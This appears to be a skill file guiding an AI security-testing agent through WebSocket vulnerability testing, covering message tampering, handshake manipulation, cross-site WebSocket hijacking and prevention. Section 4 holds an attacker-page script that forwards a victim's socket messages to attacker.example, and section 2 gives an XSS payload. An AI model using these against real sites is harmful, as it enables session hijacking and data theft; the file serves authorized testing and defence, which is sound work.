---
name: websockets
description: "Test and exploit WebSocket vulnerabilities: message tampering, handshake manipulation, input-based injection, cross-site WebSocket hijacking (CSWSH), origin/CSRF checks, and securing WebSockets. Use when apps use WebSocket or Socket.IO-style channels."
---

# WebSocket security

WebSockets start with an HTTP handshake and then provide a long-lived
bidirectional channel. Almost any web vulnerability can appear in WebSocket
messages, and the handshake can have CSRF/origin flaws.

Related skills: `csrf`, `xss-finding`, `access-control`, `authentication`.

## 1. Find and inspect WebSockets

- Use Burp Proxy/WebSockets history or `bctl network`/CDP to observe the
  `Upgrade: websocket` handshake and frames.
- Note the endpoint URL, subprotocol, cookies/tokens, custom headers sent during
  handshake, and query parameters.
- Determine if session context comes solely from handshake cookies — this is
  crucial for CSWSH.
- Check whether messages are JSON/text/binary and whether they are reflected/
  broadcast to other users.

## 2. Message manipulation

Replay/modify messages using Burp Repeater or page JS `WebSocket.send(...)` via
`bctl eval`.

Test for:

- **Injection**: SQLi, NoSQLi, command injection, SSTI, XXE, path traversal, SSRF
  in message fields.
- **XSS**: messages from attacker rendered to other users (chat, names, status);
  inject `<img src=x onerror=alert(document.domain)>`.
- **Access control / IDOR**: change user IDs/room IDs/object IDs in messages;
  subscribe to other users' channels; perform admin actions via messages.
- **Business logic/race**: rapid/parallel messages to bypass limits.
- **Output handling**: server responses rendered insecurely on client.
- **DoS**: oversized frames/reconnect floods (authorized scope only).

## 3. Handshake manipulation

Some flaws require editing the handshake:

- Reconnect/clone a WebSocket in Burp Repeater and edit handshake headers/URL.
- **Header trust**: app trusts `X-Forwarded-For`, `X-Real-IP`, or custom headers
  to make security decisions; spoof them to bypass IP allowlists or spoof identity.
- **Session context**: session is determined by handshake; try a handshake from
  a different user/session, expired token, or no auth.
- **Custom headers/subprotocols** may expose additional attack surface.
- Check origin validation: is `Origin` checked? Compare trusted vs arbitrary
  origin in handshake; some servers only validate during HTTP requests, not WS.

## 4. Cross-site WebSocket hijacking (CSWSH)

CSWSH is CSRF on the WebSocket handshake: the server authenticates solely via
cookies and has no CSRF token/unpredictable param in the handshake. Unlike
regular CSRF, the attacker page can **read** messages from the hijacked socket
(two-way interaction).

From an attacker page:

```html
<script>
var ws = new WebSocket('wss://target.example/chat');
ws.onopen = () => ws.send('{"message":"hello"}');
ws.onmessage = (e) => {
  fetch('https://attacker.example/log?d=' + encodeURIComponent(e.data));
  // or send further messages to perform actions as victim
};
</script>
```

Browsers send the target's cookies on the cross-site WebSocket handshake unless
SameSite blocks them; cookies are attached to matching domain, and the attacker
page can open the connection cross-origin. Test with a victim session:
read sensitive data, send actions, capture tokens/messages.

Mitigations: check `Origin` strictly, use CSRF tokens/nonces in handshake or
subprotocol, require a per-session token, avoid cookie-only auth, use
`SameSite` cookies (may block cross-site WS depending on browser).

## 5. Verification

Use test accounts; demonstrate an unauthorized action or data read. Capture
handshake and frames. Avoid disrupting shared chat/real users.

## 6. Prevention

- Use `wss://` (TLS) and hard-code endpoint URLs; don't build URL from user input.
- Authenticate the handshake and validate `Origin` against an allowlist.
- Protect handshake against CSRF with unpredictable tokens; don't rely solely on
  cookies.
- Treat all WebSocket data as untrusted in both directions: parameterize
  queries, validate input, encode/escape output.
- Enforce authorization on every message/action, not just connection time.
- Apply message size/rate limits and validate message schemas.
